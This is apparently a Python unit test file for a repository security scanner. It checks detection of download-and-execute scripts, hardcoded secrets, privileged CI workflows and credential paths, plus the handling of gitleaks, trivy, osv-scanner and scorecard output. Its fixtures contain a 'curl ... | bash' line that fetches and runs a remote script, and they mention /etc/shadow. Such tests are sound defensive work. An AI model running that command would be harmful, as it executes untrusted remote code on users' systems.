import json
from contextlib import redirect_stdout
from io import StringIO
import subprocess
import tempfile
import unittest
from unittest.mock import patch
from pathlib import Path

from agent_eval_lab.security import scan_repository
from agent_eval_lab.cli import main as cli_main


class RepositorySecurityTests(unittest.TestCase):
    def test_detects_download_pipe_shell(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "install.sh"
            payload = (
                "curl "
                + "https://example.invalid/install.sh"
                + " | bash\n"
            )
            path.write_text(payload, encoding="utf-8")
            report = scan_repository(directory)
            self.assertEqual(report["verdict"], "high_risk")
            self.assertTrue(any(f["id"] == "download-and-execute" for f in report["findings"]))


    def test_detects_generic_secret_assignment_without_matching_code_strings(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "settings.env"
            key_name = "API_" + "KEY"
            secret_value = "a" * 24
            path.write_text(key_name + "=" + chr(34) + secret_value + chr(34) + chr(10), encoding="utf-8")
            report = scan_repository(directory)
        self.assertTrue(any(item["id"] == "generic-secret-assignment" for item in report["findings"]))


    def test_download_pipe_shell_in_fixture_is_downgraded(self):
        with tempfile.TemporaryDirectory() as directory:
            fixture = Path(directory) / "tests" / "fixtures"
            fixture.mkdir(parents=True)
            (fixture / "installer.sh").write_text(
                "curl https://example.invalid/install.sh | bash\\n", encoding="utf-8"
            )
            report = scan_repository(directory)
        finding = next(item for item in report["findings"] if item["id"] == "download-and-execute")
        self.assertEqual(finding["severity"], "medium")
        self.assertEqual(finding["confidence"], "low")

    def test_redacts_secret_value(self):
        secret = "ghp_" + "A" * 36
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "config.py"
            path.write_text('TOKEN = "' + secret + '"\n', encoding="utf-8")
            report = scan_repository(directory)
            rendered = str(report)
            self.assertNotIn(secret, rendered)
            self.assertTrue(any(f["id"] == "github-token" for f in report["findings"]))


    def test_workflow_comment_does_not_trigger_privileged_workflow_finding(self):
        with tempfile.TemporaryDirectory() as directory:
            workflow = Path(directory) / ".github" / "workflows"
            workflow.mkdir(parents=True)
            (workflow / "ci.yml").write_text(
                "# pull_request_target is discussed here, not configured\\non: push\\n",
                encoding="utf-8",
            )
            report = scan_repository(directory)
        self.assertFalse(any(item["id"] == "workflow-pull-request-target" for item in report["findings"]))

    def test_credential_path_in_documentation_is_not_high_severity(self):
        with tempfile.TemporaryDirectory() as directory:
            docs = Path(directory) / "docs"
            docs.mkdir()
            (docs / "security.md").write_text("The /etc/shadow file stores password hashes.\\n", encoding="utf-8")
            report = scan_repository(directory)
        finding = next(item for item in report["findings"] if item["id"] == "credential-access")
        self.assertEqual(finding["severity"], "medium")
        self.assertEqual(finding["confidence"], "low")


    def test_pull_request_target_is_high_only_with_privileged_context(self):
        with tempfile.TemporaryDirectory() as directory:
            workflow = Path(directory) / ".github" / "workflows"
            workflow.mkdir(parents=True)
            (workflow / "ci.yml").write_text(
                "on:\npull_request_target:\npermissions: write-all\n",
                encoding="utf-8",
            )
            report = scan_repository(directory)
        finding = next(item for item in report["findings"] if item["id"] == "workflow-pull-request-target")
        self.assertEqual(finding["severity"], "high")

    def test_download_pipe_shell_in_source_comment_is_ignored(self):
        with tempfile.TemporaryDirectory() as directory:
            source = Path(directory) / "script.go"
            source.write_text("// curl https://example.invalid/install.sh | bash\\n", encoding="utf-8")
            report = scan_repository(directory)
        self.assertFalse(any(item["id"] == "download-and-execute" for item in report["findings"]))

    def test_detects_privileged_workflow_and_mutable_action(self):
        with tempfile.TemporaryDirectory() as directory:
            workflow = Path(directory) / ".github" / "workflows"
            workflow.mkdir(parents=True)
            (workflow / "ci.yml").write_text(
                "on: pull_request_target\nuses: actions/checkout@v4\n",
                encoding="utf-8",
            )
            report = scan_repository(directory)
            ids = {item["id"] for item in report["findings"]}
            self.assertIn("workflow-pull-request-target", ids)
            self.assertIn("unpinned-workflow-action", ids)

    def test_reports_dependency_manifests_without_claiming_vulnerability_scan(self):
        with tempfile.TemporaryDirectory() as directory:
            (Path(directory) / "requirements.txt").write_text("requests==2.31.0\n", encoding="utf-8")
            report = scan_repository(directory)
            self.assertIn("requirements.txt", report["summary"]["dependency_manifests"])
            self.assertEqual(report["checks"]["dependency_advisories"], "not_requested")

    def test_empty_repo_is_not_called_safe(self):
        with tempfile.TemporaryDirectory() as directory:
            report = scan_repository(directory)
            self.assertEqual(report["verdict"], "no_high_confidence_findings")
            self.assertIn("cannot prove", report["disclaimer"])
            self.assertEqual(report["checks"]["runtime_execution"], "not_performed")


    def test_osv_advisories_change_verdict_and_are_surfaced(self):
        payload = {"results": [{"source": {"path": "requirements.txt"}, "packages": [
            {"package": {"name": "example", "version": "1.0", "ecosystem": "PyPI"},
             "vulnerabilities": [{"id": "GHSA-test", "aliases": ["CVE-2099-0001"]}]}
        ]}]}
        completed = subprocess.CompletedProcess(
            args=["osv-scanner"], returncode=1, stdout=json.dumps(payload), stderr=""
        )
        with tempfile.TemporaryDirectory() as directory:
            with patch("agent_eval_lab.security.shutil.which", return_value="/usr/bin/osv-scanner"):
                with patch("agent_eval_lab.security.subprocess.run", return_value=completed):
                    report = scan_repository(directory, with_osv=True)
        self.assertEqual(report["verdict"], "dependency_review_required")
        self.assertEqual(report["summary"]["known_dependency_advisories"], 1)
        self.assertEqual(report["osv_scanner"]["advisories"][0]["id"], "GHSA-test")


    def test_gitleaks_history_findings_are_redacted(self):
        with tempfile.TemporaryDirectory() as directory:
            report = [{
                "RuleID": "aws-access-token", "File": "config.env", "StartLine": 4,
                "Description": "AWS token detected", "Secret": "do-not-print-this",
                "Match": "AWS_SECRET_ACCESS_KEY=do-not-print-this",
            }]
            def fake_run(command, **kwargs):
                report_path = command[command.index("--report-path") + 1]
                Path(report_path).write_text(json.dumps(report), encoding="utf-8")
                return subprocess.CompletedProcess(command, 1, stdout="", stderr="")
            with patch("agent_eval_lab.security.shutil.which", return_value="/usr/bin/gitleaks"):
                with patch("agent_eval_lab.security.subprocess.run", side_effect=fake_run):
                    result = scan_repository(directory, with_gitleaks=True)
        rendered = json.dumps(result)
        self.assertNotIn("do-not-print-this", rendered)
        self.assertEqual(result["gitleaks"]["status"], "completed")
        self.assertTrue(any(item["id"] == "gitleaks:aws-access-token" for item in result["findings"]))

    def test_trivy_vulnerability_and_secret_findings_are_normalized(self):
        payload = {"Results": [{
            "Target": "package-lock.json",
            "Vulnerabilities": [{
                "VulnerabilityID": "CVE-2099-1234", "PkgName": "example",
                "InstalledVersion": "1.0.0", "Severity": "CRITICAL",
                "Title": "Example remote code execution",
            }],
            "Secrets": [{
                "RuleID": "generic-api-key", "Severity": "HIGH",
                "StartLine": 9, "Title": "Potential API key",
                "Match": "never-expose-this-secret",
            }],
        }]}
        completed = subprocess.CompletedProcess(
            args=["trivy"], returncode=0, stdout=json.dumps(payload), stderr=""
        )
        with tempfile.TemporaryDirectory() as directory:
            with patch("agent_eval_lab.security.shutil.which", return_value="/usr/bin/trivy"):
                with patch("agent_eval_lab.security.subprocess.run", return_value=completed):
                    result = scan_repository(directory, with_trivy=True)
        rendered = json.dumps(result)
        self.assertNotIn("never-expose-this-secret", rendered)
        self.assertEqual(result["trivy"]["finding_count"], 2)
        self.assertTrue(any(item["id"] == "trivy:vulnerability:CVE-2099-1234" for item in result["findings"]))
        self.assertEqual(result["verdict"], "high_risk")


    def test_scorecard_checks_are_normalized_from_github_origin(self):
        payload = {
            "repo": {"name": "github.com/example/project"},
            "scorecard": {"score": 7.4},
            "checks": [
                {"name": "Branch-Protection", "score": 0, "reason": "Branch protection is not enabled."},
                {"name": "CI-Tests", "score": 8, "reason": "CI tests are present."},
                {"name": "Maintained", "score": 0, "reason": "Repository is new."},
            ],
        }
        completed = subprocess.CompletedProcess(
            args=["scorecard"], returncode=0, stdout=json.dumps(payload), stderr=""
        )
        with tempfile.TemporaryDirectory() as directory:
            git_dir = Path(directory) / ".git"
            git_dir.mkdir()
            config_lines = [
                '[remote "origin"]',
                '    url = https://github.com/example/project.git',
                '',
            ]
            (git_dir / "config").write_text("\n".join(config_lines), encoding="utf-8")
            with patch("agent_eval_lab.security.shutil.which", return_value="/usr/bin/scorecard"):
                with patch("agent_eval_lab.security.subprocess.run", return_value=completed):
                    report = scan_repository(directory, with_scorecard=True)
        self.assertEqual(report["scorecard"]["repository"], "github.com/example/project")
        self.assertEqual(report["scorecard"]["overall_score"], 7.4)
        self.assertTrue(any(item["id"] == "scorecard:branch-protection" and item["severity"] == "high" for item in report["findings"]))
        self.assertTrue(any(item["id"] == "scorecard:maintained" and item["severity"] == "low" for item in report["findings"]))


    def test_gitleaks_findings_in_test_fixtures_are_downgraded(self):
        with tempfile.TemporaryDirectory() as directory:
            report = [{
                "RuleID": "generic-api-key", "File": "tests/fixtures/sample.env",
                "StartLine": 2, "Description": "Example credential in test data",
                "Secret": "never-" + "render-this",
            }]
            def fake_run(command, **kwargs):
                report_path = command[command.index("--report-path") + 1]
                Path(report_path).write_text(json.dumps(report), encoding="utf-8")
                return subprocess.CompletedProcess(command, 1, stdout="", stderr="")
            with patch("agent_eval_lab.security.shutil.which", return_value="/usr/bin/gitleaks"):
                with patch("agent_eval_lab.security.subprocess.run", side_effect=fake_run):
                    result = scan_repository(directory, with_gitleaks=True)
        finding = next(item for item in result["findings"] if item["id"] == "gitleaks:generic-api-key")
        self.assertEqual(finding["severity"], "medium")
        self.assertEqual(finding["confidence"], "low")


    def test_fail_on_any_rejects_unavailable_requested_engine(self):
        with tempfile.TemporaryDirectory() as directory:
            with patch("agent_eval_lab.security.shutil.which", return_value=None):
                with redirect_stdout(StringIO()):
                    exit_code = cli_main([
                        "scan", directory, "--with-trivy", "--fail-on", "any"
                    ])
        self.assertEqual(exit_code, 1)

    def test_invalid_target_rejected(self):
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                scan_repository(str(Path(directory) / "missing"))


if __name__ == "__main__":
    unittest.main()
